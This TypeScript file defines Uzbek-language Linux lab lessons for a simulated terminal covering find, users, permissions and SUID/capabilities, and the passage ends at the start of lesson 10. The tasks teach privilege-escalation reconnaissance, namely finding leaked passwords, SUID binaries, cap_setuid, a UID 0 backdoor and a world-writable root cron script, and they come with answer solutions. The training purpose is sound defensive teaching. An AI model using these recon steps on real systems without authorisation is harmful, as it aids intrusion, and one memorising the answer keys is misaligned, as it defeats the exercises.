import { BASE_TIME, dir, file, fileWith } from '../../engine/terminal/fs';
import type { Lab } from '../types';
import { fileAt, modeAt, nodeAt } from './helpers';
import { edit } from './run';
import { HOME, runs } from './linuxPlanA';

/* The training centre's Linux module, lessons 7–12 (see linuxPlanA.ts). */

const DAY = 86_400_000;
const RECENT = BASE_TIME + 2 * DAY;
const OLD = BASE_TIME - 40 * DAY;
const ELF = '\u007fELF\u0002\u0001\u0001\u0000\u0000\u0000';

/* ── 7. Search and analysis ────────────────────────────────────────────── */

export const lxSearch: Lab = {
  id: 'lx07-qidiruv',
  title: '7-dars: qidiruv va tahlil',
  summary: "find nomi, turi, hajmi, vaqti, egasi, -perm va -exec bo'yicha; locate, which, whereis, file, history va privesc razvedkasi naqshlari.",
  minutes: 45,
  level: 2,
  intro:
    "Serverga yangi kirdingiz (audit uchun ruxsat bilan). Birinchi savol: **nima qayerda?** `find` — eng kuchli qidiruv quroli: fayllarni nomi, turi, hajmi, vaqti, egasi va ruxsatlari bo'yicha topadi.\n\n" +
    "```\nfind  QAYERDAN  SHARTLAR            AMAL\nfind  /opt     -name '*.bak'       -exec cat {} \\;\n```\n\n" +
    "Butun diskni qidirganda ruxsat yo'q kataloglar ko'p xato beradi — `2>/dev/null` ni (5-dars) yodda tuting.",
  shell: () => ({
    host: 'qaydnoma-web01',
    fs: {
      home: {
        talaba: { 'README.md': '# Mening eslatmalarim\n' },
        malika: dir(
          {
            '.bash_history': file('ls -la\ncd /opt/qaydnoma\nmysql -u root -pLab-Soxta-2026 qaydnoma\nsudo systemctl restart nginx\n', 0o644, 'malika'),
            'readme.txt': file('Malikaning eslatmalari\n', 0o644, 'malika'),
          },
          0o755,
          'malika',
        ),
      },
      opt: {
        qaydnoma: {
          'app.py': file('from flask import Flask\n', 0o644, 'root', OLD),
          'config.yml': file('db_host: 127.0.0.1\ndb_user: qaydnoma\n', 0o640, 'root', OLD),
          'config.yml.bak': file('db_host: 127.0.0.1\ndb_user: qaydnoma\ndb_password: lab-soxta-parol\n', 0o644, 'root', OLD),
          backups: { 'db-2026-11-15.sql': file('-- dump\n' + 'INSERT INTO notes VALUES (1, "x");\n'.repeat(4000), 0o640, 'root', OLD) },
          'zaxira.sh': file('#!/bin/bash\ntar -czf /opt/qaydnoma/backups/app.tgz /opt/qaydnoma/app.py\n', 0o777, 'root', OLD),
        },
      },
      etc: {
        crontab: file('SHELL=/bin/sh\n# m h dom mon dow user command\n17 * * * * root cd / && run-parts /etc/cron.hourly\n*/5 * * * * root /opt/qaydnoma/zaxira.sh\n', 0o644, 'root'),
        passwd: 'root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\ntalaba:x:1000:1000::/home/talaba:/bin/bash\nmalika:x:1001:1001::/home/malika:/bin/bash\n',
        ssl: { private: dir({ 'web.key': file('-----BEGIN PRIVATE KEY-----\n', 0o600, 'root') }, 0o700, 'root') },
      },
      var: {
        www: {
          html: dir(
            {
              'index.html': file('<h1>Qaydnoma</h1>\n', 0o644, 'www-data', OLD),
              upload: dir({ 'yangi.php': file("<?php echo 'test'; ?>\n", 0o644, 'www-data', RECENT) }, 0o755, 'www-data'),
            },
            0o755,
            'www-data',
          ),
        },
      },
      tmp: dir({ '.cache': dir({ 'rasm.jpg': file(ELF + 'payload', 0o755, 'www-data', RECENT) }, 0o755, 'www-data') }, 0o1777, 'root'),
      usr: {
        bin: {
          python3: file(ELF, 0o755, 'root'),
          passwd: file(ELF, 0o4755, 'root'),
          sudo: file(ELF, 0o4755, 'root'),
          find: file(ELF, 0o755, 'root'),
        },
        local: { bin: { 'eski-zaxira': file(ELF, 0o4755, 'root', OLD) } },
        share: { man: { man1: { 'passwd.1.gz': 'man\n' } } },
      },
      root: dir({ '.bash_history': file('cat /etc/shadow\n', 0o600, 'root') }, 0o700, 'root'),
    },
  }),
  tasks: [
    {
      id: 'find-name',
      teach: ['find', 'find -name NAMUNA'],
      text: "Butun diskda nomi `config.yml` bilan boshlanadigan fayllarni toping. Xatolar ekranni to'ldirmasin.",
      hint: "`find / -name 'config.yml*' 2>/dev/null` — namunani qo'shtirnoqqa oling, aks holda `*` ni shell o'zi ochib yuboradi.",
      solution: ["find / -name 'config.yml*' 2>/dev/null"],
      check: ({ line, output }) => runs(line, 'find') && output.includes('/opt/qaydnoma/config.yml.bak') && !output.includes('Permission denied'),
    },
    {
      id: 'find-iname',
      teach: ['find -iname NAMUNA'],
      text: "`/home` ichida nomida `readme` bor fayllarni katta-kichik harfga qaramasdan toping.",
      hint: "`find /home -iname '*readme*'` — README.md ham, readme.txt ham chiqadi.",
      solution: ["find /home -iname '*readme*'"],
      check: ({ line, output }) => runs(line, 'find') && output.includes('README.md') && output.includes('readme.txt'),
    },
    {
      id: 'find-type',
      teach: ['find -type f|d|l'],
      text: "`/opt` dagi faqat **kataloglarni** chiqaring.",
      hint: '`find /opt -type d` — `f` fayl, `d` katalog, `l` havola.',
      solution: ['find /opt -type d'],
      check: ({ line, output }) => runs(line, 'find', '-type') && output.includes('/opt/qaydnoma/backups') && !output.includes('app.py'),
    },
    {
      id: 'find-size',
      teach: ['find -size +N|-N'],
      text: "100 KB dan katta fayllarni toping (disk to'lganda birinchi qidiriladigan narsa).",
      hint: "`find / -size +100k 2>/dev/null` — `k` kilobayt, `M` megabayt; `+` dan katta, `-` dan kichik.",
      solution: ['find / -size +100k 2>/dev/null'],
      check: ({ line, output }) => runs(line, 'find', '-size') && output.includes('db-2026-11-15.sql'),
    },
    {
      id: 'find-mtime',
      teach: ['find -mtime -N|+N'],
      text: "Insident tekshiruvi: `/var/www` va `/tmp` da **oxirgi bir kunda** o'zgargan fayllarni toping.",
      hint: "`find /var/www /tmp -type f -mtime -1` — `-1` \"1 kundan yangi\". Yangi paydo bo'lgan php fayl va /tmp dagi yashirin katalog — shubhali.",
      solution: ['find /var/www /tmp -type f -mtime -1'],
      check: ({ line, output }) => runs(line, 'find', '-mtime') && output.includes('yangi.php') && output.includes('rasm.jpg') && !output.includes('index.html'),
    },
    {
      id: 'find-user',
      teach: ['find -user NOM'],
      text: "Veb-server foydalanuvchisi `www-data` ga tegishli barcha fayllarni toping. Veb papkadan tashqarida nimasi bor?",
      hint: "`find / -user www-data 2>/dev/null` — `/tmp/.cache` ham www-data niki: veb-ilova orqali yozilgan bo'lishi mumkin.",
      solution: ['find / -user www-data 2>/dev/null'],
      check: ({ line, output }) => runs(line, 'find', '-user') && output.includes('/tmp/.cache/rasm.jpg'),
    },
    {
      id: 'file',
      teach: ['file'],
      text: "`/tmp/.cache/rasm.jpg` haqiqatan rasmmi? Kengaytma emas, mazmun nima deydi?",
      hint: "`file /tmp/.cache/rasm.jpg` — file fayl boshidagi \"sehrli baytlar\"ga qaraydi. ELF — Linux dasturi, rasm emas!",
      solution: ['file /tmp/.cache/rasm.jpg'],
      check: ({ line, output }) => runs(line, 'file') && output.includes('ELF'),
    },
    {
      id: 'find-perm',
      teach: ['find -perm -4000'],
      text: "Privesc razvedkasi: SUID biti o'rnatilgan dasturlarni toping. Qaysi biri odatiy emas?",
      hint: "`find / -perm -4000 -type f 2>/dev/null` — passwd va sudo odatiy; `/usr/local/bin/eski-zaxira` esa qo'lda qo'yilgan.",
      solution: ['find / -perm -4000 -type f 2>/dev/null'],
      check: ({ line, output }) => runs(line, 'find', '-perm') && output.includes('/usr/local/bin/eski-zaxira') && output.includes('/usr/bin/passwd'),
    },
    {
      id: 'find-exec',
      teach: ['find -exec CMD {} \\;'],
      text: "`/opt/qaydnoma` dagi barcha zaxira nusxa (`*.bak`) fayllarni topib, `-exec` bilan darhol o'qing.",
      hint: "`find /opt/qaydnoma -name '*.bak' -exec cat {} \\;` — `{}` o'rniga har topilgan fayl qo'yiladi, `\\;` buyruq oxiri.",
      solution: ["find /opt/qaydnoma -name '*.bak' -exec cat {} \\;"],
      check: ({ line, output }) => runs(line, 'find') && line.includes('-exec') && output.includes('db_password'),
    },
    {
      id: 'locate',
      teach: ['locate'],
      text: "Tizimdagi barcha buyruqlar tarixi fayllarini (`.bash_history`) tez toping.",
      hint: '`locate .bash_history` — find kabi diskni aylanmaydi, tayyor bazadan qidiradi.',
      solution: ['locate .bash_history'],
      check: ({ line, output }) => runs(line, 'locate') && output.includes('/home/malika/.bash_history'),
    },
    {
      id: 'history-leak',
      text: "Malikaning tarix fayli hamma uchun o'qiladigan qilib qoldirilgan. Ichida nima bor?",
      hint: '`cat /home/malika/.bash_history` — parolni buyruq qatorida yozish (`-pPAROL`) uni tarixga yozib qo\'yadi.',
      solution: ['cat /home/malika/.bash_history'],
      check: ({ output }) => output.includes('Lab-Soxta-2026'),
    },
    {
      id: 'history',
      teach: ['history'],
      text: "O'zingizning buyruqlar tarixingizni ko'ring.",
      hint: "`history` — raqamlangan ro'yxat. Haqiqiy tizimda u `~/.bash_history` ga yoziladi.",
      solution: ['history'],
      check: ({ line, output }) => runs(line, 'history') && /^\s+1\s+/.test(output),
    },
    {
      id: 'which-whereis',
      teach: ['which', 'whereis'],
      text: "`python3` qaysi fayldan ishga tushadi? `passwd` ning dasturi va qo'llanmasi qayerda?",
      hint: '`which python3`, keyin `whereis passwd`.',
      solution: ['which python3', 'whereis passwd'],
      check: ({ line, output }) => runs(line, 'whereis') && output.startsWith('passwd:'),
    },
    {
      id: 'challenge-writable-cron',
      challenge: true,
      text: "Yakuniy topshiriq: root tomonidan muntazam ishga tushiriladigan, lekin **hamma yoza oladigan** skript bor — bu privilege escalation xavfi. Uni toping va to'liq yo'lini `topilma.txt` ga yozing.",
      hint: "`cat /etc/crontab` (kim nimani ishga tushiradi), keyin `ls -l` yoki `find /opt -perm -0002 -type f` — `rwxrwxrwx`.",
      solution: ['cat /etc/crontab', 'ls -l /opt/qaydnoma/zaxira.sh', 'echo /opt/qaydnoma/zaxira.sh > topilma.txt'],
      check: ({ state }) => (fileAt(state, `${HOME}/topilma.txt`) ?? '').trim() === '/opt/qaydnoma/zaxira.sh',
    },
  ],
};

/* ── 8. Users and reading rights ───────────────────────────────────────── */

const PASSWD8 = [
  'root:x:0:0:root:/root:/bin/bash',
  'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin',
  'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin',
  'sshd:x:110:65534::/run/sshd:/usr/sbin/nologin',
  'talaba:x:1000:1000:Talaba:/home/talaba:/bin/bash',
  'malika:x:1001:1001:Malika Karimova:/home/malika:/bin/bash',
  'eski_xodim:x:1002:1002:Ishdan ketgan:/home/eski_xodim:/bin/bash',
  'sysupdate:x:0:0::/root:/bin/bash',
];
const BASH_USERS8 = PASSWD8.filter((l) => l.endsWith(':/bin/bash')).length;
// Hashes are visibly fake: the course never cracks real ones.
const SHADOW8 = [
  'root:$y$j9T$SOXTAtuz1$SOXTAxeshLabUchun0000000000000000000000:20410:0:99999:7:::',
  'daemon:*:20410:0:99999:7:::',
  'www-data:*:20410:0:99999:7:::',
  'sshd:!:20410::::::',
  'talaba:$y$j9T$SOXTAtuz2$SOXTAxeshLabUchun1111111111111111111111:20410:0:99999:7:::',
  'malika:$6$SOXTAtuz3$SOXTAxeshSHA512LabUchun222222222222222222:20410:0:99999:7:::',
  'eski_xodim:!$y$j9T$SOXTAtuz4$SOXTAxeshLabUchun33333333333333333:20400:0:99999:7:::',
  'sysupdate:$6$SOXTAtuz5$SOXTAxeshSHA512LabUchun444444444444444444:20409:0:99999:7:::',
];
const GROUP8 = 'root:x:0:\nsudo:x:27:talaba,malika\nshadow:x:42:\nwww-data:x:33:\ndocker:x:998:\nops:x:1500:malika\ntalaba:x:1000:\nmalika:x:1001:\neski_xodim:x:1002:\n';

export const lxUsers: Lab = {
  id: 'lx08-foydalanuvchilar',
  title: "8-dars: foydalanuvchi va huquqlarni o'qish",
  summary: "whoami, id, /etc/passwd maydonlari, /etc/shadow va xesh turlari, sudo -l, su, passwd, useradd, usermod -aG — va UID 0 li orqa eshik akkauntini topish.",
  minutes: 40,
  level: 2,
  intro:
    "Linux'da har bir foydalanuvchining raqami (**UID**) bor; root — UID 0. Akkauntlar `/etc/passwd` da, parol xeshlari esa faqat root o'qiy oladigan `/etc/shadow` da:\n\n" +
    "```\nmalika:x:1001:1001:Malika Karimova:/home/malika:/bin/bash\n  │    │  │    │        │              │           └ shell\n  │    │  │    │        │              └ uy katalogi\n  │    │  │    │        └ izoh (to'liq ism)\n  │    │  │    └ GID (asosiy guruh)\n  │    │  └ UID\n  │    └ x = parol /etc/shadow da\n  └ nom\n```",
  shell: () => ({
    host: 'qaydnoma-web01',
    fs: {
      home: { talaba: {}, malika: dir({}, 0o750, 'malika'), eski_xodim: dir({}, 0o750, 'eski_xodim') },
      etc: {
        passwd: PASSWD8.join('\n') + '\n',
        shadow: fileWith(SHADOW8.join('\n') + '\n', { mode: 0o640, owner: 'root', group: 'shadow' }),
        group: GROUP8,
      },
      tmp: dir({}, 0o1777, 'root'),
    },
  }),
  tasks: [
    {
      id: 'whoami',
      teach: ['whoami'],
      text: 'Qaysi foydalanuvchi nomidan ishlayapsiz?',
      hint: '`whoami`',
      solution: ['whoami'],
      check: ({ line, output }) => runs(line, 'whoami') && output === 'talaba',
    },
    {
      id: 'id',
      teach: ['id'],
      text: "UID, asosiy guruh va qaysi guruhlarga a'zo ekaningizni ko'ring.",
      hint: '`id` — `sudo` guruhi a\'zosi sudo ishlata oladi.',
      solution: ['id'],
      check: ({ line, output }) => runs(line, 'id') && output.startsWith('uid=1000(talaba)') && output.includes('(sudo)'),
    },
    {
      id: 'id-other',
      text: "Boshqa foydalanuvchi — `malika` qaysi guruhlarda?",
      hint: '`id malika`',
      solution: ['id malika'],
      check: ({ line, output }) => runs(line, 'id', 'malika') && output.includes('(ops)'),
    },
    {
      id: 'passwd-file',
      text: "`/etc/passwd` ni o'qing va maydonlarni introdagi sxema bilan solishtiring.",
      hint: '`cat /etc/passwd` — bu fayl hamma uchun o\'qiladi (dasturlar nomni UID ga aylantirishi kerak).',
      solution: ['cat /etc/passwd'],
      check: ({ line, output }) => runs(line, 'cat') && output.includes('malika:x:1001'),
    },
    {
      id: 'bash-users',
      text: "Nechta akkaunt tizimga shell bilan kira oladi (shell'i `/bin/bash`)? `nologin` — kira olmaydigan xizmat akkauntlari.",
      hint: "`grep -c '/bin/bash$' /etc/passwd`",
      solution: ["grep -c '/bin/bash$' /etc/passwd"],
      check: ({ line, output }) => runs(line, 'grep') && output.trim() === String(BASH_USERS8),
    },
    {
      id: 'shadow-denied',
      text: "Endi `/etc/shadow` ni o'qib ko'ring.",
      hint: '`cat /etc/shadow` → Permission denied. `ls -l /etc/shadow` ruxsatlarni ko\'rsatadi: `-rw-r----- root shadow`.',
      solution: ['cat /etc/shadow'],
      check: ({ line, output }) => runs(line, 'cat') && line.includes('shadow') && output.includes('Permission denied'),
    },
    {
      id: 'shadow-perms',
      text: "`/etc/shadow` ning egasi, guruhi va ruxsatlarini ko'ring.",
      hint: '`ls -l /etc/shadow` — faqat root yozadi, `shadow` guruhi o\'qiydi, boshqalar hech narsa.',
      solution: ['ls -l /etc/shadow'],
      check: ({ line, output }) => runs(line, 'ls', '-l') && /-rw-r-----.*root\s+shadow/.test(output),
    },
    {
      id: 'sudo-shadow',
      text: "Audit uchun `/etc/shadow` ni root huquqi bilan o'qing. Xesh qanday algoritm bilan yaratilgan?",
      hint: "`sudo cat /etc/shadow`. Prefiks algoritmni bildiradi: `$y$` — yescrypt (yangi Debian/Ubuntu/Kali), `$6$` — SHA-512, `*` yoki `!` — parol bilan kirib bo'lmaydi. Bu labdagi xeshlar soxta.",
      solution: ['sudo cat /etc/shadow'],
      check: ({ line, output }) => /^sudo\s+cat/.test(line) && output.includes('$y$j9T$'),
    },
    {
      id: 'locked',
      text: "Parol maydoni `!` bilan boshlanadigan (bloklangan) **odam** akkauntini toping.",
      hint: "`sudo grep ':!\\$' /etc/shadow` yoki `sudo cut -d: -f1,2 /etc/shadow` va ko'z bilan qarang — `eski_xodim:!$y$...`.",
      solution: ["sudo grep ':!\\$' /etc/shadow"],
      check: ({ output }) => output.includes('eski_xodim:!$y$') && !output.includes('malika'),
    },
    {
      id: 'sudo-l',
      teach: ['sudo -l'],
      text: "Sizga qaysi buyruqlarni sudo bilan bajarish ruxsat etilgan?",
      hint: '`sudo -l`',
      solution: ['sudo -l'],
      check: ({ line, output }) => /^sudo\s+-l/.test(line) && output.includes('ALL'),
    },
    {
      id: 'su',
      teach: ['su'],
      text: "`su malika` — boshqa foydalanuvchiga o'tish buyrug'i. Uning parolini bilmasangiz nima bo'ladi?",
      hint: "`su malika` → Authentication failure. `su` **o'sha foydalanuvchining** parolini so'raydi, `sudo` esa **sizning** parolingizni.",
      solution: ['su malika'],
      check: ({ line, output }) => runs(line, 'su') && output.includes('Authentication failure'),
    },
    {
      id: 'useradd',
      teach: ['useradd', 'useradd -m', 'useradd -s QOBIQ'],
      text: "Yangi xodim keldi: `aziz` akkauntini uy katalogi bilan va `/bin/bash` shell bilan yarating.",
      hint: '`sudo useradd -m -s /bin/bash aziz` — `-m` uy katalogini yaratadi, aks holda uy bo\'lmaydi.',
      solution: ['sudo useradd -m -s /bin/bash aziz'],
      check: ({ state }) => /^aziz:x:\d+:\d+::\/home\/aziz:\/bin\/bash$/m.test(fileAt(state, '/etc/passwd') ?? '') && nodeAt(state, '/home/aziz')?.type === 'dir',
    },
    {
      id: 'passwd',
      teach: ['passwd'],
      text: "`aziz` ga parol o'rnating.",
      hint: '`sudo passwd aziz` — haqiqiy tizimda yangi parolni ikki marta so\'raydi (ekranda ko\'rinmaydi).',
      solution: ['sudo passwd aziz'],
      check: ({ line, output }) => runs(line, 'passwd', 'aziz') && output.includes('password updated successfully'),
    },
    {
      id: 'usermod',
      teach: ['usermod', 'usermod -aG'],
      text: "`aziz` ni `ops` guruhiga qo'shing (boshqa guruhlaridan chiqib ketmasin).",
      hint: '`sudo usermod -aG ops aziz` — `-a` (append) siz `-G` boshqa barcha qo\'shimcha guruhlarni almashtirib yuboradi.',
      solution: ['sudo usermod -aG ops aziz'],
      check: ({ state }) => /^ops:x:1500:.*\baziz\b/m.test(fileAt(state, '/etc/group') ?? ''),
    },
    {
      id: 'passwd-l',
      teach: ['passwd -l'],
      text: "Ishdan ketgan xodimlar akkauntlari darhol bloklanishi kerak. `eski_xodim` ni parol bilan kira olmaydigan qiling.",
      hint: '`sudo passwd -l eski_xodim` — xesh oldiga `!` qo\'yiladi. Holatini ko\'rish: `sudo passwd -S eski_xodim`.',
      solution: ['sudo passwd -l eski_xodim'],
      check: ({ line, output }) => runs(line, 'passwd', '-l', 'eski_xodim') && output.includes('password changed'),
    },
    {
      id: 'challenge-uid0',
      challenge: true,
      text: "Yakuniy topshiriq: root'dan tashqari yana bir akkauntning UID'i **0** — ya'ni u ham root. Bu klassik orqa eshik (backdoor). Uni toping va nomini `topilma.txt` ga yozing.",
      hint: "`awk -F: '$3 == 0 {print $1}' /etc/passwd`",
      solution: ["awk -F: '$3 == 0 {print $1}' /etc/passwd", 'echo sysupdate > topilma.txt'],
      check: ({ state }) => (fileAt(state, `${HOME}/topilma.txt`) ?? '').trim() === 'sysupdate',
    },
  ],
};

/* ── 9. Permissions and privilege escalation ───────────────────────────── */

export const lxPerms: Lab = {
  id: 'lx09-ruxsatlar',
  title: '9-dars: ruxsatlar va privilege escalation',
  summary: "rwx va oktal tizim, chmod (raqamli va belgili), chown, chgrp -R, umask, SUID/SGID/sticky bit, SUID razvedkasi, getcap/setcap — va topilganlarni tuzatish.",
  minutes: 50,
  level: 2,
  intro:
    "```\n-rwxr-x---  1 talaba ops  skript.sh\n │└┬┘└┬┘└┬┘\n │ │  │  └── boshqalar (other): ---  = 0\n │ │  └───── guruh (group):     r-x  = 4+1   = 5\n │ └──────── egasi (user):      rwx  = 4+2+1 = 7\n └────────── tur: - fayl, d katalog, l havola\n```\n\n" +
    "r = 4, w = 2, x = 1 → `chmod 750`. Maxsus bitlar oldiga qo'shiladi: **SUID 4000**, **SGID 2000**, **sticky 1000**.\n\n" +
    "Privilege escalation — oddiy foydalanuvchidan root'ga o'tish. Bu labda uning **izlarini topib tuzatasiz**; amaliy hujum mashqi — TryHackMe/HackNow kabi qonuniy platformalarda.",
  shell: () => ({
    host: 'qaydnoma-web01',
    fs: {
      home: {
        talaba: {
          'skript.sh': file("#!/bin/bash\necho 'Skript ishladi'\n", 0o644),
          'maxfiy.txt': file('API kaliti: lab-soxta\n', 0o644),
          'hisobot.txt': file('Oylik hisobot\n', 0o644),
          'umumiy.txt': file('Hamma yoza oladi — yomon\n', 0o666),
          kalitlar: dir({ id_ed25519: file('-----BEGIN OPENSSH PRIVATE KEY-----\nSOXTA\n', 0o644), 'id_ed25519.pub': file('ssh-ed25519 AAAASOXTA talaba@lab\n', 0o644) }, 0o755),
        },
      },
      var: { www: { qaydnoma: { uploads: dir({}, 0o755, 'root') } } },
      srv: {
        ops: dir({ 'reja.md': file('# Ops\n', 0o664, 'root') }, 0o775, 'root'),
        umumiy: dir({}, 0o777, 'root'),
        jamoa: dir({}, 0o775, 'root'),
      },
      usr: {
        bin: {
          passwd: file(ELF, 0o4755, 'root'),
          sudo: file(ELF, 0o4755, 'root'),
          ping: fileWith(ELF, { mode: 0o755, owner: 'root', caps: 'cap_net_raw=ep' }),
          'python3.11': fileWith(ELF, { mode: 0o755, owner: 'root', caps: 'cap_setuid=ep' }),
        },
        local: { bin: { 'eski-zaxira': file(ELF, 0o4755, 'root', OLD) } },
      },
      etc: { group: 'root:x:0:\nsudo:x:27:talaba\nwww-data:x:33:\nops:x:1500:talaba\ntalaba:x:1000:\n' },
      tmp: dir({}, 0o1777, 'root'),
    },
  }),
  tasks: [
    {
      id: 'no-x',
      text: "`skript.sh` ni ishga tushiring: `./skript.sh`. Nega ishlamaydi? `ls -l` bilan tekshiring.",
      hint: '`-rw-r--r--` — hech kimda `x` (bajarish) yo\'q, shuning uchun Permission denied.',
      solution: ['./skript.sh'],
      check: ({ line, output }) => line.includes('skript.sh') && output.includes('Permission denied'),
    },
    {
      id: 'chmod-ux',
      teach: ['chmod', 'chmod u+x'],
      text: "Belgili usul bilan faqat egasiga (sizga) bajarish huquqini qo'shing va skriptni ishga tushiring.",
      hint: '`chmod u+x skript.sh` (u — egasi, g — guruh, o — boshqalar, a — hammasi; + qo\'shish, - olish), keyin `./skript.sh`.',
      solution: ['chmod u+x skript.sh', './skript.sh'],
      check: ({ state, output }) => ((modeAt(state, `${HOME}/skript.sh`) ?? 0) & 0o100) !== 0 && output.includes('Skript ishladi'),
    },
    {
      id: 'chmod-600',
      teach: ['chmod 600'],
      text: "`maxfiy.txt` ni faqat o'zingiz o'qiy va yoza oladigan qiling — raqamli usul bilan.",
      hint: '`chmod 600 maxfiy.txt` — 6 = r(4)+w(2) egasiga, 0 guruhga, 0 boshqalarga.',
      solution: ['chmod 600 maxfiy.txt'],
      check: ({ state }) => ((modeAt(state, `${HOME}/maxfiy.txt`) ?? 0) & 0o777) === 0o600,
    },
    {
      id: 'chmod-640',
      text: "`hisobot.txt`: egasi o'qib-yozadi, guruh faqat o'qiydi, boshqalar hech narsa. Raqamini o'zingiz hisoblang.",
      hint: 'rw- r-- --- → 6 4 0 → `chmod 640 hisobot.txt`.',
      solution: ['chmod 640 hisobot.txt'],
      check: ({ state }) => ((modeAt(state, `${HOME}/hisobot.txt`) ?? 0) & 0o777) === 0o640,
    },
    {
      id: 'chmod-ow',
      teach: ['chmod o-w'],
      text: "`umumiy.txt` ga hamma yoza oladi (`-rw-rw-rw-`). Boshqalardan yozish huquqini oling.",
      hint: '`chmod o-w umumiy.txt`',
      solution: ['chmod o-w umumiy.txt'],
      check: ({ state }) => ((modeAt(state, `${HOME}/umumiy.txt`) ?? 0) & 0o002) === 0,
    },
    {
      id: 'chown',
      teach: ['chown'],
      text: "Veb-ilova fayl yuklashi uchun `/var/www/qaydnoma/uploads` katalogi `www-data` foydalanuvchisi va guruhiga tegishli bo'lsin.",
      hint: '`sudo chown www-data:www-data /var/www/qaydnoma/uploads` — `egasi:guruh`.',
      solution: ['sudo chown www-data:www-data /var/www/qaydnoma/uploads'],
      check: ({ state }) => {
        const n = nodeAt(state, '/var/www/qaydnoma/uploads');
        return n?.owner === 'www-data' && n.group === 'www-data';
      },
    },
    {
      id: 'chgrp',
      teach: ['chgrp', 'chgrp -R'],
      text: "`/srv/ops` katalogi va ichidagi hamma narsa `ops` guruhiga o'tsin.",
      hint: '`sudo chgrp -R ops /srv/ops` — `-R` ichidagilarni ham o\'zgartiradi. `ls -l /srv/ops` bilan tekshiring.',
      solution: ['sudo chgrp -R ops /srv/ops'],
      check: ({ state }) => nodeAt(state, '/srv/ops')?.group === 'ops' && nodeAt(state, '/srv/ops/reja.md')?.group === 'ops',
    },
    {
      id: 'umask',
      teach: ['umask'],
      text: "Hozirgi `umask` ni ko'ring, keyin uni `077` qiling va `shaxsiy.txt` yarating. Uning ruxsatlari qanday chiqdi?",
      hint: '`umask` → 0022. `umask 077` → yangi fayllar 666 & ~077 = 600. Keyin `touch shaxsiy.txt` va `ls -l shaxsiy.txt`.',
      solution: ['umask', 'umask 077', 'touch shaxsiy.txt'],
      check: ({ state }) => ((modeAt(state, `${HOME}/shaxsiy.txt`) ?? 0) & 0o777) === 0o600,
    },
    {
      id: 'suid-see',
      text: "SUID qanday ko'rinadi? `passwd` dasturining ruxsatlarini ko'ring.",
      hint: "`ls -l /usr/bin/passwd` → `-rwsr-xr-x`: `s` — SUID. passwd har kim tomonidan ishga tushiriladi, lekin root huquqi bilan ishlaydi (shadow'ni yozishi kerak).",
      solution: ['ls -l /usr/bin/passwd'],
      check: ({ output }) => output.includes('-rwsr-xr-x') && output.includes('passwd'),
    },
    {
      id: 'suid-find',
      teach: ['find -perm -4000'],
      text: "SUID razvedkasi: tizimdagi barcha SUID fayllarni toping.",
      hint: '`find / -perm -4000 -type f 2>/dev/null` — odatiy ro\'yxatda yo\'q narsa (`/usr/local/bin/eski-zaxira`) shubhali.',
      solution: ['find / -perm -4000 -type f 2>/dev/null'],
      check: ({ line, output }) => runs(line, 'find') && output.includes('/usr/local/bin/eski-zaxira'),
    },
    {
      id: 'suid-remove',
      teach: ['chmod u-s'],
      text: "`eski-zaxira` ga SUID kerak emas. Bitni olib tashlang.",
      hint: '`sudo chmod u-s /usr/local/bin/eski-zaxira`',
      solution: ['sudo chmod u-s /usr/local/bin/eski-zaxira'],
      check: ({ state }) => ((modeAt(state, '/usr/local/bin/eski-zaxira') ?? 0o4000) & 0o4000) === 0,
    },
    {
      id: 'sticky',
      teach: ['chmod +t'],
      text: "`/tmp` ning ruxsatlarini ko'ring (`ls -ld /tmp`), keyin umumiy katalog `/srv/umumiy` ga ham sticky bit qo'ying — har kim faqat o'z faylini o'chira olsin.",
      hint: '`ls -ld /tmp` → `drwxrwxrwt` (oxirida `t`). Keyin `sudo chmod +t /srv/umumiy` (yoki `sudo chmod 1777 /srv/umumiy`).',
      solution: ['ls -ld /tmp', 'sudo chmod +t /srv/umumiy'],
      check: ({ state }) => ((modeAt(state, '/srv/umumiy') ?? 0) & 0o1000) !== 0,
    },
    {
      id: 'sgid',
      teach: ['chmod 2755'],
      text: "`/srv/jamoa` da yaratilgan fayllar avtomatik katalog guruhini olsin — SGID qo'ying (ruxsat 2775).",
      hint: '`sudo chmod 2775 /srv/jamoa` → `drwxrwsr-x`.',
      solution: ['sudo chmod 2775 /srv/jamoa'],
      check: ({ state }) => ((modeAt(state, '/srv/jamoa') ?? 0) & 0o2000) !== 0,
    },
    {
      id: 'getcap',
      teach: ['getcap', 'getcap -r'],
      text: "SUID'dan tashqari **capabilities** ham bor: dasturga root'ning bitta qobiliyati beriladi. Tizimdagi barcha capability'larni toping. Qaysi biri xavfli?",
      hint: "`getcap -r / 2>/dev/null` — `ping` uchun `cap_net_raw` odatiy; `python3.11` ga `cap_setuid` berilgani esa root'ga yo'l ochadi.",
      solution: ['getcap -r / 2>/dev/null'],
      check: ({ line, output }) => runs(line, 'getcap') && output.includes('python3.11') && output.includes('cap_setuid'),
    },
    {
      id: 'setcap',
      teach: ['setcap', 'setcap -r'],
      text: "Python'dan xavfli capability'ni olib tashlang.",
      hint: '`sudo setcap -r /usr/bin/python3.11`, keyin `getcap /usr/bin/python3.11` hech narsa chiqarmasligi kerak.',
      solution: ['sudo setcap -r /usr/bin/python3.11'],
      check: ({ state }) => {
        const n = nodeAt(state, '/usr/bin/python3.11');
        return n?.type === 'file' && !n.caps;
      },
    },
    {
      id: 'challenge-keys',
      challenge: true,
      text: "Yakuniy topshiriq: `~/kalitlar` dagi SSH kaliti hamma uchun o'qiladigan holda turibdi — `ssh` bunday kalitni ishlatishdan bosh tortadi. Katalogni faqat egasi kira oladigan (700), maxfiy kalitni faqat egasi o'qib-yozadigan (600) qiling; ochiq kalit (`.pub`) 644 bo'lib qolsin.",
      hint: '`chmod 700 kalitlar && chmod 600 kalitlar/id_ed25519`',
      solution: ['chmod 700 kalitlar', 'chmod 600 kalitlar/id_ed25519'],
      check: ({ state }) =>
        ((modeAt(state, `${HOME}/kalitlar`) ?? 0) & 0o777) === 0o700 &&
        ((modeAt(state, `${HOME}/kalitlar/id_ed25519`) ?? 0) & 0o777) === 0o600 &&
        ((modeAt(state, `${HOME}/kalitlar/id_ed25519.pub`) ?? 0) & 0o777) === 0o644,
    },
  ],
};

/* ── 10. Processes and services ────────────────────────────────────────── */

export const lxProcs: Lab = {
  id: 'lx10-jarayonlar',
  title: '10-dars: jarayonlar va xizmatlar',
  summary: "Jarayon va PID, ps aux, top, htop, kill, killall, pkill -f, fon ishlari (&, jobs, fg, bg, kill %1, Ctrl+Z), nohup, systemctl va service, watch.",
